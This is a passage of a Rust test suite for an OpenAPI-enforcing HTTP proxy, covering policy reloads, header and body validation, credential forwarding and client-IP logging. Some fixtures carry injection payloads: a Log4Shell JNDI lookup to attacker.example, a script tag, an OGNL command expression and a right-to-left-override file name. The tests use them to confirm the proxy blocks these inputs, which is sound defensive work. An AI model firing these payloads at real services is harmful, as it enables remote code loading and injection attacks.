    held.write_all(b"Host: public.test\r\n\r\n").await.unwrap();
    let mut response = Vec::new();
    timeout(Duration::from_secs(2), held.read_to_end(&mut response))
        .await
        .unwrap()
        .unwrap();
    assert_status(&response, 200);
    let events = proxy.stop().await;
    assert_eq!(backend.accepted(), 1);
    assert!(events.iter().any(|e| e["reason"] == "connection_limit"));
}

#[tokio::test]
async fn shutdown_aborts_incomplete_requests_at_drain_deadline() {
    let backend = Backend::start().await;
    let limits = Limits {
        header_timeout: Duration::from_secs(5),
        shutdown_timeout: Duration::from_millis(150),
        ..Limits::default()
    };
    let proxy = Running::start(backend.address, Mode::Enforce, limits).await;
    let mut socket = TcpStream::connect(proxy.address).await.unwrap();
    socket
        .write_all(b"GET /items/a HTTP/1.1\r\n")
        .await
        .unwrap();
    let started = Instant::now();
    let events = proxy.stop().await;
    assert!(started.elapsed() < Duration::from_secs(2));
    assert_eq!(backend.accepted(), 0);
    assert!(events.iter().any(|e| e["kind"] == "shutdown"));
}

/// The real compiled example policy, not the test fixture.
fn compiled_example() -> Arc<dyn RequestPolicy> {
    let spec = include_bytes!("../examples/openapi.yaml");
    Arc::new(crate::enforcement::CompiledPolicy::new(
        crate::policy::Policy::compile(spec).unwrap(),
        [0xcd; 32],
    ))
}

fn item_post(body: &str) -> Vec<u8> {
    format!(
        "POST /api/items HTTP/1.1\r\nHost: public.test\r\nContent-Type: application/json\r\nContent-Length: {}\r\n\r\n{body}",
        body.len()
    )
    .into_bytes()
}

#[tokio::test]
async fn compiled_policy_forwards_only_conforming_requests() {
    let backend = Backend::start().await;
    let proxy = Running::start_with(
        compiled_example(),
        backend.address,
        Mode::Enforce,
        Limits::default(),
    )
    .await;
    let allowed = exchange(
        proxy.address,
        b"GET /api/items/7?verbose=true HTTP/1.1\r\nHost: public.test\r\nX-Tenant: alpha\r\n\r\n",
    )
    .await;
    assert_status(&allowed, 200);
    let created = exchange(proxy.address, &item_post(r#"{"name":"pen","quantity":2}"#)).await;
    assert_status(&created, 200);
    assert_eq!(backend.accepted(), 2);
    for (request, status) in [
        (
            b"GET /api/items/7 HTTP/1.1\r\nHost: public.test\r\n\r\n".to_vec(),
            400,
        ),
        (
            b"GET /api/items/0?verbose=true HTTP/1.1\r\nHost: public.test\r\nX-Tenant: alpha\r\n\r\n"
                .to_vec(),
            400,
        ),
        (
            b"GET /api/items/7?debug=1 HTTP/1.1\r\nHost: public.test\r\nX-Tenant: alpha\r\n\r\n"
                .to_vec(),
            400,
        ),
        (
            b"PUT /api/items/7 HTTP/1.1\r\nHost: public.test\r\n\r\n".to_vec(),
            404,
        ),
        (
            b"GET /items/7 HTTP/1.1\r\nHost: public.test\r\n\r\n".to_vec(),
            404,
        ),
        (item_post(r#"{"name":"pen","quantity":0}"#), 400),
        (item_post(r#"{"name":"pen","quantity":1,"extra":true}"#), 400),
        (item_post(r#"{"name":"a","name":"b","quantity":1}"#), 400),
        (
            b"POST /api/items HTTP/1.1\r\nHost: public.test\r\nContent-Length: 0\r\n\r\n"
                .to_vec(),
            400,
        ),
    ] {
        let response = exchange(proxy.address, &request).await;
        assert_status(&response, status);
    }
    let events = proxy.stop().await;
    // Denials never open an upstream connection.
    assert_eq!(backend.accepted(), 2);
    let digest = "cd".repeat(32);
    assert!(events.iter().all(|e| e["policy_digest"] == digest.as_str()));
    let reasons: Vec<_> = events
        .iter()
        .filter(|e| e["kind"] == "request")
        .map(|e| (e["operation"].clone(), e["reason"].clone()))
        .collect();
    assert_eq!(
        reasons,
        [
            ("/api/items/{id}", "allowed"),
            ("/api/items", "allowed"),
            ("/api/items/{id}", "invalid_parameter"),
            ("/api/items/{id}", "invalid_parameter"),
            ("/api/items/{id}", "invalid_parameter"),
            ("unmatched", "method_not_allowed"),
            ("unmatched", "unknown_route"),
            ("/api/items", "body_schema_violation"),
            ("/api/items", "body_schema_violation"),
            ("/api/items", "invalid_json"),
            ("/api/items", "invalid_request"),
        ]
        .map(|(operation, reason)| (json!(operation), json!(reason)))
    );
}

#[tokio::test]
async fn compiled_policy_observe_mode_forwards_every_policy_violation() {
    let backend = Backend::start().await;
    let proxy = Running::start_with(
        compiled_example(),
        backend.address,
        Mode::Observe,
        Limits::default(),
    )
    .await;
    let cases = [
        (
            item_post(r#"{"name":"pen","quantity":0}"#),
            "/api/items",
            "body_schema_violation",
        ),
        (
            item_post(r#"{"name":"a","name":"b","quantity":1}"#),
            "/api/items",
            "invalid_json",
        ),
        (item_post("{"), "/api/items", "invalid_json"),
        (
            b"GET /api/items/7 HTTP/1.1\r\nHost: public.test\r\n\r\n".to_vec(),
            "/api/items/{id}",
            "invalid_parameter",
        ),
        (
            b"PUT /api/items/7 HTTP/1.1\r\nHost: public.test\r\n\r\n".to_vec(),
            "unmatched",
            "method_not_allowed",
        ),
        (
            b"GET /items/7 HTTP/1.1\r\nHost: public.test\r\n\r\n".to_vec(),
            "unmatched",
            "unknown_route",
        ),
        // The first integration's token refresh: `{}` to an operation without a body.
        (
            b"DELETE /api/items/7 HTTP/1.1\r\nHost: public.test\r\nContent-Type: application/json\r\nContent-Length: 2\r\n\r\n{}"
                .to_vec(),
            "/api/items/{id}",
            "invalid_request",
        ),
    ];
    for (request, _, _) in &cases {
        assert_status(&exchange(proxy.address, request).await, 200);
    }
    let events = proxy.stop().await;
    assert_eq!(backend.accepted(), cases.len());
    let observed: Vec<_> = events
        .iter()
        .filter(|e| e["kind"] == "request")
        .map(|e| {
            (
                e["decision"].clone(),
                e["operation"].clone(),
                e["reason"].clone(),
            )
        })
        .collect();
    assert_eq!(
        observed,
        cases.map(|(_, operation, reason)| (json!("would_block"), json!(operation), json!(reason)))
    );
}

#[tokio::test]
async fn compiled_policy_accepts_requests_relayed_by_a_reverse_proxy() {
    let backend = Backend::start().await;
    let proxy = Running::start_with(
        compiled_example(),
        backend.address,
        Mode::Enforce,
        Limits::default(),
    )
    .await;
    // Headers a typical TLS-terminating reverse proxy (here: Caddy) adds.
    let relayed = b"GET /api/health HTTP/1.1\r\nHost: public.test\r\nUser-Agent: curl/8\r\nAccept: */*\r\nAccept-Encoding: gzip\r\nVia: 1.1 Caddy\r\nX-Forwarded-For: 192.0.2.1\r\nX-Forwarded-Host: public.test\r\nX-Forwarded-Proto: https\r\n\r\n";
    assert_status(&exchange(proxy.address, relayed).await, 200);
    let events = proxy.stop().await;
    assert_eq!(backend.accepted(), 1);
    let request = events.iter().find(|e| e["kind"] == "request").unwrap();
    assert_eq!(request["reason"], "allowed");
}

/// A Chromium fetch() POST from a same-origin SPA, relayed by Caddy (#24).
fn browser_post() -> String {
    let body = r#"{"name":"a","quantity":1}"#;
    format!(
        "POST /api/items HTTP/1.1\r\nHost: app.example\r\nContent-Type: application/json\r\nContent-Length: {}\r\nAccept: application/json, text/plain, */*\r\nAccept-Encoding: gzip, deflate, br, zstd\r\nAccept-Language: de-DE,de;q=0.9,en;q=0.8\r\nAuthorization: Bearer token\r\nOrigin: https://app.example\r\nReferer: https://app.example/plan?week=51\r\nPriority: u=1, i\r\nSec-Ch-Ua: \"Chromium\";v=\"131\", \"Not_A Brand\";v=\"24\"\r\nSec-Ch-Ua-Mobile: ?0\r\nSec-Ch-Ua-Platform: \"Windows\"\r\nSec-Fetch-Dest: empty\r\nSec-Fetch-Mode: cors\r\nSec-Fetch-Site: same-origin\r\nUser-Agent: Mozilla/5.0 ${{jndi:ldap://attacker.example/a}}\r\nVia: 1.1 Caddy\r\nX-Forwarded-For: 192.0.2.1\r\n\r\n{body}",
        body.len()
    )
}

/// In BROWSER_METADATA order, which is the order events report them in.
const BROWSER_METADATA_SENT: [&str; 10] = [
    "user-agent",
    "accept-language",
    "referer",
    "priority",
    "sec-fetch-site",
    "sec-fetch-mode",
    "sec-fetch-dest",
    "sec-ch-ua",
    "sec-ch-ua-mobile",
    "sec-ch-ua-platform",
];

#[tokio::test]
async fn enforce_admits_browser_requests_but_withholds_their_metadata() {
    let backend = Backend::start().await;
    let proxy = Running::start_with(
        compiled_example(),
        backend.address,
        Mode::Enforce,
        Limits::default(),
    )
    .await;
    assert_status(
        &exchange(proxy.address, browser_post().as_bytes()).await,
        200,
    );
    {
        let requests = backend.requests.lock().unwrap();
        let seen = &requests[0].headers;
        // Kept: authentication, CORS and content negotiation.
        assert_eq!(seen["origin"], "https://app.example");
        assert_eq!(seen["authorization"], "Bearer token");
        assert_eq!(seen["accept-encoding"], "gzip, deflate, br, zstd");
        // Withheld: unvalidated client metadata, including a hostile User-Agent.
        for name in BROWSER_METADATA_SENT {
            assert!(!seen.contains_key(name), "{name} reached the backend");
        }
        assert!(!seen.contains_key("x-forwarded-for"));
    }
    let undeclared = b"GET /api/health HTTP/1.1\r\nHost: app.example\r\nX-Requested-With: XMLHttpRequest\r\n\r\n";
    assert_status(&exchange(proxy.address, undeclared).await, 400);
    let events = proxy.stop().await;
    assert_eq!(backend.accepted(), 1);
    let request = events.iter().find(|e| e["kind"] == "request").unwrap();
    assert_eq!(request["decision"], "allow");
    assert_eq!(request["metadata_headers"], json!(BROWSER_METADATA_SENT));
    let blocked = events
        .iter()
        .filter(|e| e["kind"] == "request")
        .nth(1)
        .unwrap();
    assert!(blocked.get("metadata_headers").is_none());
    let serialized = serde_json::to_string(&events).unwrap();
    for secret in ["week=51", "de-DE", "Bearer", "jndi", "Mozilla"] {
        assert!(!serialized.contains(secret), "{secret}");
    }
}

#[tokio::test]
async fn observe_forwards_browser_metadata_unchanged_and_reports_it() {
    let backend = Backend::start().await;
    let proxy = Running::start_with(
        compiled_example(),
        backend.address,
        Mode::Observe,
        Limits::default(),
    )
    .await;
    assert_status(
        &exchange(proxy.address, browser_post().as_bytes()).await,
        200,
    );
    {
        let requests = backend.requests.lock().unwrap();
        let seen = &requests[0].headers;
        assert_eq!(seen["referer"], "https://app.example/plan?week=51");
        assert_eq!(seen["sec-fetch-site"], "same-origin");
        assert_eq!(seen["accept-language"], "de-DE,de;q=0.9,en;q=0.8");
    }
    let events = proxy.stop().await;
    let request = events.iter().find(|e| e["kind"] == "request").unwrap();
    assert_eq!(request["decision"], "allow");
    assert_eq!(request["metadata_headers"], json!(BROWSER_METADATA_SENT));
    let serialized = serde_json::to_string(&events).unwrap();
    for secret in ["week=51", "de-DE", "jndi", "Mozilla"] {
        assert!(!serialized.contains(secret), "{secret}");
    }
}

#[tokio::test]
async fn malformed_infrastructure_headers_are_denied_as_invalid_header() {
    let hostile: [&[u8]; 3] = [
        b"GET /api/health HTTP/1.1\r\nHost: app.example\r\nAuthorization: Bearer ${jndi:ldap://attacker.example/a}\r\n\r\n",
        b"GET /api/health HTTP/1.1\r\nHost: app.example\r\nOrigin: https://app.example/<script>\r\n\r\n",
        b"GET /api/health HTTP/1.1\r\nHost: app.example\r\nAccept: %{(#cmd='id')}\r\n\r\n",
    ];
    for mode in [Mode::Enforce, Mode::Observe] {
        let backend = Backend::start().await;
        let proxy =
            Running::start_with(compiled_example(), backend.address, mode, Limits::default()).await;
        for request in hostile {
            let status = if mode == Mode::Enforce { 400 } else { 200 };
            assert_status(&exchange(proxy.address, request).await, status);
        }
        let events = proxy.stop().await;
        let requests: Vec<_> = events.iter().filter(|e| e["kind"] == "request").collect();
        assert_eq!(requests.len(), hostile.len());
        for event in requests {
            assert_eq!(event["reason"], "invalid_header");
            assert_eq!(event["operation"], "/api/health");
            let decision = if mode == Mode::Enforce {
                "block"
            } else {
                "would_block"
            };
            assert_eq!(event["decision"], decision);
        }
        // Enforce opens no upstream connection; observe forwards unchanged.
        let forwarded = if mode == Mode::Enforce {
            0
        } else {
            hostile.len()
        };
        assert_eq!(backend.accepted(), forwarded);
        let serialized = serde_json::to_string(&events).unwrap();
        for value in ["jndi", "script", "cmd"] {
            assert!(!serialized.contains(value), "{value}");
        }
    }
}

#[tokio::test]
async fn unsafe_body_strings_are_denied_as_unsafe_string() {
    let body = r#"{"name":"invoice\u202Efdp.exe","quantity":1}"#;
    let request = format!(
        "POST /api/items HTTP/1.1\r\nHost: app.example\r\nContent-Type: application/json\r\nContent-Length: {}\r\n\r\n{body}",
        body.len()
    );
    for mode in [Mode::Enforce, Mode::Observe] {
        let backend = Backend::start().await;
        let proxy =
            Running::start_with(compiled_example(), backend.address, mode, Limits::default()).await;
        let status = if mode == Mode::Enforce { 400 } else { 200 };
        assert_status(&exchange(proxy.address, request.as_bytes()).await, status);
        let events = proxy.stop().await;
        let event = events.iter().find(|e| e["kind"] == "request").unwrap();
        assert_eq!(event["reason"], "unsafe_string");
        assert_eq!(event["operation"], "/api/items");
        let decision = if mode == Mode::Enforce {
            "block"
        } else {
            "would_block"
        };
        assert_eq!(event["decision"], decision);
        let forwarded = usize::from(mode == Mode::Observe);
        assert_eq!(backend.accepted(), forwarded);
        let serialized = serde_json::to_string(&events).unwrap();
        for excerpt in ["invoice", "fdp", "202E", "\u{202E}"] {
            assert!(!serialized.contains(excerpt), "{excerpt}");
        }
    }
}

#[tokio::test]
async fn secured_operations_require_and_forward_declared_credentials() {
    let spec = br#"{
        "openapi":"3.0.3","info":{"title":"t","version":"1"},
        "components":{"securitySchemes":{
            "key":{"type":"apiKey","in":"header","name":"X-Api-Key"},
            "session":{"type":"apiKey","in":"cookie","name":"sid"}
        }},
        "security":[{"key":[]},{"session":[]}],
        "paths":{"/me":{"get":{"responses":{"200":{"description":"ok"}}}}}
    }"#;
    let policy: Arc<dyn RequestPolicy> = Arc::new(crate::enforcement::CompiledPolicy::new(
        crate::policy::Policy::compile(spec).unwrap(),
        [0xab; 32],
    ));
    let bare = b"GET /me HTTP/1.1\r\nHost: app.example\r\n\r\n";
    let keyed = b"GET /me HTTP/1.1\r\nHost: app.example\r\nX-Api-Key: key-secret-1\r\n\r\n";
    let cookied =
        b"GET /me HTTP/1.1\r\nHost: app.example\r\nCookie: tracking=t1; sid=sid-secret-2\r\n\r\n";
    for mode in [Mode::Enforce, Mode::Observe] {
        let backend = Backend::start().await;
        let proxy =
            Running::start_with(policy.clone(), backend.address, mode, Limits::default()).await;
        let missing = if mode == Mode::Enforce { 401 } else { 200 };
        assert_status(&exchange(proxy.address, bare).await, missing);
        assert_status(&exchange(proxy.address, keyed).await, 200);
        assert_status(&exchange(proxy.address, cookied).await, 200);
        let events = proxy.stop().await;
        let reasons: Vec<_> = events
            .iter()
            .filter(|e| e["kind"] == "request")
            .map(|e| (e["decision"].clone(), e["reason"].clone()))
            .collect();
        let missing = if mode == Mode::Enforce {
            "block"
        } else {
            "would_block"
        };
        assert_eq!(
            reasons,
            [
                (json!(missing), json!("missing_credentials")),
                (json!("allow"), json!("allowed")),
                (json!("allow"), json!("allowed")),
            ]
        );
        let recorded = backend.requests.lock().unwrap();
        let (key, cookie) = (&recorded[recorded.len() - 2], &recorded[recorded.len() - 1]);
        assert_eq!(key.headers["x-api-key"], "key-secret-1");
        let expected = if mode == Mode::Enforce {
            "sid=sid-secret-2"
        } else {
            "tracking=t1; sid=sid-secret-2"
        };
        assert_eq!(cookie.headers["cookie"], expected);
        drop(recorded);
        let serialized = serde_json::to_string(&events).unwrap();
        for secret in ["key-secret-1", "sid-secret-2", "tracking"] {
            assert!(!serialized.contains(secret), "{secret}");
        }
    }
}

#[tokio::test]
async fn bodies_over_the_operation_limit_are_refused_before_reading() {
    // The example POST /api/items schema bounds its body to a few KiB.
    let declared_only = b"POST /api/items HTTP/1.1\r\nHost: app.example\r\nContent-Type: application/json\r\nContent-Length: 500000\r\n\r\n";
    let chunk = format!("{{\"name\":\"a\",\"quantity\":1}}{}", " ".repeat(8000));
    let chunked = format!(
        "POST /api/items HTTP/1.1\r\nHost: app.example\r\nContent-Type: application/json\r\nTransfer-Encoding: chunked\r\n\r\n{:x}\r\n{chunk}\r\n",
        chunk.len()
    );
    let backend = Backend::start().await;
    let proxy = Running::start_with(
        compiled_example(),
        backend.address,
        Mode::Enforce,
        Limits::default(),
    )
    .await;
    // Neither request sends a complete body: the answer must not wait for one.
    assert_status(&exchange(proxy.address, declared_only).await, 413);
    assert_status(&exchange(proxy.address, chunked.as_bytes()).await, 413);
    let events = proxy.stop().await;
    let requests: Vec<_> = events.iter().filter(|e| e["kind"] == "request").collect();
    assert_eq!(requests.len(), 2);
    for event in requests {
        assert_eq!(event["decision"], "block");
        assert_eq!(event["reason"], "request_too_large");
        assert_eq!(event["operation"], "/api/items");
    }
    assert_eq!(backend.accepted(), 0);

    // Observe mode reads up to the fixed limit and forwards, reporting the
    // reason enforce would give.
    let backend = Backend::start().await;
    let proxy = Running::start_with(
        compiled_example(),
        backend.address,
        Mode::Observe,
        Limits::default(),
    )
    .await;
    let request = format!(
        "POST /api/items HTTP/1.1\r\nHost: app.example\r\nContent-Type: application/json\r\nContent-Length: {}\r\n\r\n{chunk}",
        chunk.len()
    );
    assert_status(&exchange(proxy.address, request.as_bytes()).await, 200);
    let events = proxy.stop().await;
    let event = events.iter().find(|e| e["kind"] == "request").unwrap();
    assert_eq!(event["decision"], "would_block");
    assert_eq!(event["reason"], "request_too_large");
    assert_eq!(event["operation"], "/api/items");
    assert_eq!(backend.accepted(), 1);
}

const EXAMPLE_SPEC: &str = include_str!("../examples/openapi.yaml");

/// The example policy without its `POST /items` operation.
fn compiled_without_item_post() -> crate::enforcement::CompiledPolicy {
    let (head, tail) = EXAMPLE_SPEC.split_once("  /items:\n").unwrap();
    let (_, components) = tail.split_once("components:\n").unwrap();
    let spec = format!("{head}components:\n{components}");
    crate::enforcement::CompiledPolicy::new(
        crate::policy::Policy::compile(spec.as_bytes()).unwrap(),
        [0xef; 32],
    )
}

fn request_digests(events: &[Value]) -> Vec<(String, String)> {
    events
        .iter()
        .filter(|e| e["kind"] == "request")
        .map(|e| {
            (
                e["reason"].as_str().unwrap().to_owned(),
                e["policy_digest"].as_str().unwrap()[..2].to_owned(),
            )
        })
        .collect()
}

#[tokio::test]
async fn reload_applies_to_new_requests_without_closing_the_listener() {
    let backend = Backend::start().await;
    let proxy = Running::start_with(
        compiled_example(),
        backend.address,
        Mode::Enforce,
        Limits::default(),
    )
    .await;
    let item = item_post(r#"{"name":"pen","quantity":2}"#);
    assert_status(&exchange(proxy.address, &item).await, 200);
    assert_eq!(backend.accepted(), 1);

    let replacement = compiled_without_item_post();
    let operations = replacement.operation_count();
    assert_eq!(operations, 3);
    proxy.proxy.activate(Arc::new(replacement), operations);

    // The same listener now denies the removed operation before any upstream use.
    assert_status(&exchange(proxy.address, &item).await, 404);
    assert_eq!(backend.accepted(), 1);
    let still_declared =
        b"GET /api/items/7 HTTP/1.1\r\nHost: public.test\r\nX-Tenant: alpha\r\n\r\n";
    assert_status(&exchange(proxy.address, still_declared).await, 200);
    assert_eq!(backend.accepted(), 2);

    let events = proxy.stop().await;
    assert_eq!(
        request_digests(&events),
        [
            ("allowed", "cd"),
            ("unknown_route", "ef"),
            ("allowed", "ef")
        ]
        .map(|(reason, digest)| (reason.to_owned(), digest.to_owned()))
    );
    let reloaded: Vec<_> = events
        .iter()
        .filter(|e| e["kind"] == "policy_reloaded")
        .collect();
    assert_eq!(reloaded.len(), 1);
    assert_eq!(reloaded[0]["policy_digest"], "ef".repeat(32));
    assert_eq!(reloaded[0]["previous_digest"], "cd".repeat(32));
    assert_eq!(reloaded[0]["operations"], 3);
    let shutdown = events.iter().find(|e| e["kind"] == "shutdown").unwrap();
    assert_eq!(shutdown["policy_digest"], "ef".repeat(32));
}

#[tokio::test]
async fn in_flight_request_keeps_the_policy_it_started_with() {
    let backend = Backend::start().await;
    let proxy = Running::start_with(
        compiled_example(),
        backend.address,
        Mode::Enforce,
        Limits::default(),
    )
    .await;
    let request = item_post(r#"{"name":"pen","quantity":2}"#);
    let split = request.len() - 8;
    let mut socket = TcpStream::connect(proxy.address).await.unwrap();
    socket.write_all(&request[..split]).await.unwrap();
    // The request ID is assigned after the policy snapshot is taken.
    timeout(Duration::from_secs(5), async {
        while proxy.proxy.request_ids.load(Ordering::SeqCst) < 2 {
            tokio::time::sleep(Duration::from_millis(5)).await;
        }
    })
    .await
    .expect("request handler started");

    let replacement = compiled_without_item_post();
    let operations = replacement.operation_count();
    proxy.proxy.activate(Arc::new(replacement), operations);

    socket.write_all(&request[split..]).await.unwrap();
    let mut response = Vec::new();
    timeout(Duration::from_secs(5), socket.read_to_end(&mut response))
        .await
        .unwrap()
        .unwrap();
    assert_status(&response, 200);
    assert_eq!(backend.accepted(), 1);
    // A request that starts after the reload uses the new policy.
    assert_status(&exchange(proxy.address, &request).await, 404);
    assert_eq!(backend.accepted(), 1);

    let events = proxy.stop().await;
    assert_eq!(
        request_digests(&events),
        [("allowed", "cd"), ("unknown_route", "ef")]
            .map(|(reason, digest)| (reason.to_owned(), digest.to_owned()))
    );
}

#[tokio::test]
async fn rejected_reload_keeps_the_active_policy_and_keeps_serving() {
    let backend = Backend::start().await;
    let proxy = Running::start_with(
        compiled_example(),
        backend.address,
        Mode::Enforce,
        Limits::default(),
    )
    .await;
    let trigger = Arc::new(tokio::sync::Notify::new());
    let attempts = Arc::new(AtomicUsize::new(0));
    let counted = Arc::clone(&attempts);
    let reloads = tokio::spawn(crate::reload::run(
        Arc::clone(&trigger),
        Arc::clone(&proxy.proxy),
        move || {
            counted.fetch_add(1, Ordering::SeqCst);
            Err(crate::reload::ReloadError::RestartRequired)
        },
    ));
    trigger.notify_one();
    timeout(Duration::from_secs(5), async {
        let recorded = || {
            let bytes = proxy.capture.0.lock().unwrap();
            bytes.windows(22).any(|w| w == b"policy_reload_rejected")
        };
        while !recorded() {
            tokio::time::sleep(Duration::from_millis(5)).await;
        }
    })
    .await
    .expect("rejection recorded");
    assert_eq!(attempts.load(Ordering::SeqCst), 1);

    let item = item_post(r#"{"name":"pen","quantity":2}"#);
    assert_status(&exchange(proxy.address, &item).await, 200);
    assert_eq!(backend.accepted(), 1);

    reloads.abort();
    let _ = reloads.await;
    let events = proxy.stop().await;
    let rejected = events
        .iter()
        .find(|e| e["kind"] == "policy_reload_rejected")
        .unwrap();
    assert_eq!(rejected["reason"], "restart_required");
    assert_eq!(rejected["policy_digest"], "cd".repeat(32));
    assert!(events.iter().all(|e| e["kind"] != "policy_reloaded"));
    assert!(
        events
            .iter()
            .all(|e| e["policy_digest"] == "cd".repeat(32).as_str())
    );
}

#[tokio::test]
async fn reload_triggers_during_a_compile_coalesce_into_one_follow_up() {
    let backend = Backend::start().await;
    let proxy = Running::start_with(
        compiled_example(),
        backend.address,
        Mode::Enforce,
        Limits::default(),
    )
    .await;
    let (entered, mut compiles) = tokio::sync::mpsc::unbounded_channel();
    let (release_sender, release_receiver) = std::sync::mpsc::channel::<()>();
    let release = Arc::new(Mutex::new(release_receiver));
    let active = Arc::new(AtomicUsize::new(0));
    let overlapped = Arc::new(AtomicUsize::new(0));
    let load = {
        let release = Arc::clone(&release);
        let active = Arc::clone(&active);
        let overlapped = Arc::clone(&overlapped);
        move || {
            if active.fetch_add(1, Ordering::SeqCst) > 0 {
                overlapped.fetch_add(1, Ordering::SeqCst);
            }
            entered.send(()).unwrap();
            release.lock().unwrap().recv().unwrap();
            active.fetch_sub(1, Ordering::SeqCst);
            Ok(compiled_without_item_post())
        }
    };
    let trigger = Arc::new(tokio::sync::Notify::new());
    let reloads = tokio::spawn(crate::reload::run(
        Arc::clone(&trigger),
        Arc::clone(&proxy.proxy),
        load,
    ));

    trigger.notify_one();
    timeout(Duration::from_secs(5), compiles.recv())
        .await
        .unwrap()
        .unwrap();
    // A burst while the first compile is blocked.
    for _ in 0..5 {
        trigger.notify_one();
    }
    release_sender.send(()).unwrap();
    timeout(Duration::from_secs(5), compiles.recv())
        .await
        .unwrap()
        .unwrap();
    release_sender.send(()).unwrap();
    // No further compile follows the single coalesced one.
    assert!(
        timeout(Duration::from_millis(200), compiles.recv())
            .await
            .is_err()
    );
    assert_eq!(overlapped.load(Ordering::SeqCst), 0);

    reloads.abort();
    let _ = reloads.await;
    let events = proxy.stop().await;
    let reloaded = events
        .iter()
        .filter(|e| e["kind"] == "policy_reloaded")
        .count();
    assert_eq!(reloaded, 2);
}

#[tokio::test]
async fn shutdown_during_a_reload_compile_is_not_delayed_by_it() {
    let backend = Backend::start().await;
    let proxy = Running::start_with(
        compiled_example(),
        backend.address,
        Mode::Enforce,
        Limits::default(),
    )
    .await;
    let (entered, mut compiles) = tokio::sync::mpsc::unbounded_channel();
    let (release, blocked) = std::sync::mpsc::channel::<()>();
    let blocked = Arc::new(Mutex::new(blocked));
    let trigger = Arc::new(tokio::sync::Notify::new());
    let reloads = tokio::spawn(crate::reload::run(
        Arc::clone(&trigger),
        Arc::clone(&proxy.proxy),
        move || {
            entered.send(()).unwrap();
            let _ = blocked.lock().unwrap().recv();
            Ok(compiled_without_item_post())
        },
    ));
    trigger.notify_one();
    timeout(Duration::from_secs(5), compiles.recv())
        .await
        .unwrap()
        .unwrap();
    // As in `serve`: stop reloading, then shut down. The blocked compile
    // holds no event sink, so the final flush completes without it.
    reloads.abort();
    let _ = reloads.await;
    let events = timeout(Duration::from_secs(10), proxy.stop())
        .await
        .expect("shutdown not delayed by the compile");
    drop(release);
    assert!(events.iter().all(|e| e["kind"] != "policy_reloaded"));
    assert_eq!(events.last().unwrap()["kind"], "dropped_events");
}

/// Forwarding metadata a client could try to inject, plus the contract headers.
const RELAYED_ITEM: &[u8] = b"GET /api/items/7 HTTP/1.1\r\nHost: public.test\r\nX-Tenant: alpha\r\nX-Forwarded-For: 203.0.113.9\r\nX-Forwarded-Proto: https\r\nX-Forwarded-Host: Public.Test\r\nX-Forwarded-Port: 443\r\nForwarded: for=198.51.100.1\r\nX-Real-IP: 198.51.100.1\r\nVia: 1.1 Caddy\r\n\r\n";

fn forwarding_seen(backend: &Backend) -> Vec<(String, String)> {
    let requests = backend.requests.lock().unwrap();
    let mut seen: Vec<_> = requests[0]
        .headers
        .iter()
        .filter(|(name, _)| {
            matches!(name.as_str(), "forwarded" | "via" | "x-real-ip")
                || name.as_str().starts_with("x-forwarded-")
        })
        .map(|(name, value)| (name.to_string(), value.to_str().unwrap().to_owned()))
        .collect();
    seen.sort();
    seen
}

fn request_clients(events: &[Value]) -> Vec<Value> {
    events
        .iter()
        .filter(|e| e["kind"] == "request")
        .map(|e| e.get("client").cloned().unwrap_or(Value::Null))
        .collect()
}

#[tokio::test]
async fn by_default_forwarding_headers_are_removed_and_no_client_is_logged() {
    let backend = Backend::start().await;
    let proxy = Running::start_with(
        compiled_example(),
        backend.address,
        Mode::Enforce,
        Limits::default(),
    )
    .await;
    assert_status(&exchange(proxy.address, RELAYED_ITEM).await, 200);
    assert!(forwarding_seen(&backend).is_empty());
    let events = proxy.stop().await;
    assert_eq!(request_clients(&events), [Value::Null]);
    let text = serde_json::to_string(&events).unwrap();
    assert!(!text.contains("203.0.113") && !text.contains("198.51.100"));
}

#[tokio::test]
async fn trusted_proxy_headers_are_forwarded_normalized_with_a_full_client() {
    let backend = Backend::start().await;
    let proxy = Running::start_trusting(
        compiled_example(),
        backend.address,
        Mode::Enforce,
        Limits::default(),
        Some(ClientIdentity::Full),
    )
    .await;
    // The policy accepts the contract headers without declaring them.
    assert_status(&exchange(proxy.address, RELAYED_ITEM).await, 200);
    assert_eq!(
        forwarding_seen(&backend),
        [
            ("x-forwarded-for", "203.0.113.9"),
            ("x-forwarded-host", "public.test"),
            ("x-forwarded-proto", "https"),
        ]
        .map(|(name, value)| (name.to_owned(), value.to_owned()))
    );
    let events = proxy.stop().await;
    assert_eq!(request_clients(&events), [json!("203.0.113.9")]);
    let text = serde_json::to_string(&events).unwrap();
    assert!(!text.contains("198.51.100"), "only the proxy's address");
}

#[tokio::test]
async fn truncated_client_identifier_is_logged_for_allowed_and_denied_requests() {
    let backend = Backend::start().await;
    let proxy = Running::start_trusting(
        compiled_example(),
        backend.address,
        Mode::Enforce,
        Limits::default(),
        Some(ClientIdentity::Truncated),
    )
    .await;
    assert_status(&exchange(proxy.address, RELAYED_ITEM).await, 200);
    let denied =
        b"GET /admin HTTP/1.1\r\nHost: public.test\r\nX-Forwarded-For: 2001:db8:abcd:12::7\r\n\r\n";
    assert_status(&exchange(proxy.address, denied).await, 404);
    assert_eq!(backend.accepted(), 1);
    // The backend still receives the full address.
    assert_eq!(forwarding_seen(&backend)[0].1, "203.0.113.9");
    let events = proxy.stop().await;
    assert_eq!(
        request_clients(&events),
        [json!("203.0.113.0"), json!("2001:db8:abcd::")]
    );
    let text = serde_json::to_string(&events).unwrap();
    assert!(!text.contains("203.0.113.9") && !text.contains("2001:db8:abcd:12"));
}

#[tokio::test]
async fn malformed_trusted_forwarding_is_denied_before_upstream_use() {
    let backend = Backend::start().await;
    let proxy = Running::start_trusting(
        compiled_example(),
        backend.address,
        Mode::Observe,
        Limits::default(),
        Some(ClientIdentity::Full),
    )
    .await;
    // Blocks even in observe mode: a transport check, not a policy decision.
    for header in [
        "X-Forwarded-For: 203.0.113.9:51234",
        "X-Forwarded-For: 203.0.113.9\r\nX-Forwarded-For: 198.51.100.1",
        "X-Forwarded-Proto: wss",
        "X-Forwarded-Host: user@public.test",
    ] {
        let request = format!(
            "GET /api/items/7 HTTP/1.1\r\nHost: public.test\r\nX-Tenant: alpha\r\n{header}\r\n\r\n"
        );
        assert_status(&exchange(proxy.address, request.as_bytes()).await, 400);
    }
    assert_eq!(backend.accepted(), 0);
    let events = proxy.stop().await;
    let reasons: Vec<_> = events
        .iter()
        .filter(|e| e["kind"] == "request")
        .map(|e| (e["reason"].clone(), e["decision"].clone()))
        .collect();
    assert_eq!(
        reasons,
        vec![(json!("invalid_forwarding"), json!("block")); 4]
    );
    // Invalid values never become client identifiers or event text.
    assert_eq!(request_clients(&events), vec![Value::Null; 4]);
    let text = serde_json::to_string(&events).unwrap();
